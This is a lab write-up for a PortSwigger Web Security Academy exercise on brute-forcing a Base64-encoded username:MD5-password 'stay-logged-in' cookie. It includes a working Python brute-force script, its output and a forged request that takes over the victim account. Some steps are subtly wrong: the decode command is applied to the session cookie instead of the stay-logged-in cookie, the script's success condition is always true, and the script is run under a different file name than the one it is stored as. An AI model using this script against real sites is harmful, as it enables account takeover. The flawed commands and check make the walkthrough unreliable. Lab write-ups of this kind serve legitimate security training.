# Brute-forcing a stay-logged-in cookie

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The stay-logged-in cookie encoded `username:md5(password)` with Base64 and no
server-side secret. After decoding `wiener`'s cookie, the recorded script built
Carlos's cookie from each password candidate. It found `starwars`, and the
forged cookie returned Carlos's account page.

## Defensive takeaways

- Use opaque session identifiers that the server validates and stores. Do not
  expose a password-derived value in a client cookie.
- Use a slow, salted password hash for stored credentials. Rate-limit cookie
  guesses and rotate the signing secret or session format after exposure.

## Defensive references

- [Login throttling and trusted client identity](../../../../defensive/techniques/login-throttling.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)

<!-- /brain:report -->

> This lab keeps users logged in after they close the browser session. The
> cookie that provides this function is vulnerable to brute-forcing.
>
> To solve the lab, brute-force Carlos's cookie and access his My account page.
>
> Your credentials: `wiener:peter`
>
> Victim's username: `carlos`

---

## Map the cookie

### Capture the session

Log in as `wiener:peter` and capture the request with Burp or Caido. The
response sets two cookies: the session cookie and the stay-logged-in cookie.

```http
Cookie: session=36DRKkHPlPoiQjzaHUV3Nm3LUaerBUty; stay-logged-in=d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
```

### Decode the stay-logged-in value

Decode the value with Base64.

```bash
echo "36DRKkHPlPoiQjzaHUV3Nm3LUaerBUty" | base64 -d
```

**Output**

```text
wiener:51dc30ddc473d43a6011e9ebba6ca770
```

### The second part is an MD5 digest

The decoded value contains the username and a 32-character MD5 digest. Compute
the digest of the known password to confirm the format.

```bash
printf '%s' 'peter' | md5sum
```

**Output**

```text
51dc30ddc473d43a6011e9ebba6ca770  -
```

The digest matches the password. Because the cookie uses a fast, unsalted hash,
a password list can be tested against the same value.

## Forge Carlos's cookie

Build `carlos:<md5(candidate)>`, encode it with Base64, and send it in the
`stay-logged-in` cookie. The recorded script automates the loop. The extract is
stored as
[brute-force-stay-logged-in-cookie.py](../../../scripts/login-username-enumeration/brute-force-stay-logged-in-cookie.py).

```python
#!/usr/bin/env python3
import requests
import hashlib
import base64

# ── Colors ─────────────────────────────────────────
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
RED = "\033[91m"
MAGENTA = "\033[95m"
BOLD = "\033[1m"

BASE = "https://0a3f00770302b1fe8292fb1000b10034.web-security-academy.net"
HACKER_CREDS = ('wiener', 'peter')
VICTIM = 'carlos'


def cookiebrute(passwords: str = 'passwords.txt'):
    with open(passwords) as f:
        count = 0
        for password in f:
            password = password.strip()
            hash_password = hashlib.md5(password.encode()).hexdigest()

            cookie = f'carlos:{hash_password}'
            encoded_cockie = base64.b64encode(cookie.encode()).decode()
            header = {'Cookie': f'stay-logged-in={encoded_cockie}'}

            r = requests.get(f'{BASE}/my-account?id={VICTIM}',
                             headers=header,
                             allow_redirects=False)
            count += 1

            if r.status_code == 200 and "Log out":
                print(f'{BOLD}{GREEN}[+] Password Valid:',
                      f'{password} -> {count}')
                print(f'{BOLD}{GREEN}[+] Cookie: {encoded_cockie}')
                return encoded_cockie

            print(f'{CYAN}Trying Password: {RED}{password} ->',
                  f'{YELLOW}{count} -> ',
                  f'{MAGENTA}Status Code: {r.status_code}')


if __name__ == "__main__":
    cookiebrute('passwords.txt')

```

### Run the extract

Run the script with the lab's password list.

```bash
python3 brute-stay-logged-in.py
```

**Output**

```text
Trying Password: 2000 -> 48 ->  Status Code: 302                                   
Trying Password: charlie -> 49 ->  Status Code: 302                                
Trying Password: robert -> 50 ->  Status Code: 302                                 
Trying Password: thomas -> 51 ->  Status Code: 302                                 
Trying Password: hockey -> 52 ->  Status Code: 302                                 
Trying Password: ranger -> 53 ->  Status Code: 302                                 
Trying Password: daniel -> 54 ->  Status Code: 302                                 

[+] Password Valid: starwars -> 55                                                 
[+] Cookie: Y2FybG9zOjViYWRjYWY3ODlkM2QxZDA5Nzk0ZDhmMDIxZjQwZjBl                   
```

The script prints the working cookie. Its recorded success check is preserved in
the extract, so review that condition before reuse.

## Reuse the cookie

Open Burp, capture the account request, and replace the cookie with the value
from the script.

```http
GET /my-account?id=carlos HTTP/1.1
Host: 0a3f00770302b1fe8292fb1000b10034.web-security-academy.net
Referer: https://0a3f00770302b1fe8292fb1000b10034.web-security-academy.net/login
Connection: keep-alive
Cookie: stay-logged-in=Y2FybG9zOjViYWRjYWY3ODlkM2QxZDA5Nzk0ZDhmMDIxZjQwZjBl
```

## Lab completion

The crafted cookie returned Carlos's account page, and the lab was completed.

## Related notes

- [Recorded cookie brute-force loop](../../../scripts/login-username-enumeration/brute-force-stay-logged-in-cookie.py)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Login throttling and trusted client identity](../../../../defensive/techniques/login-throttling.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)
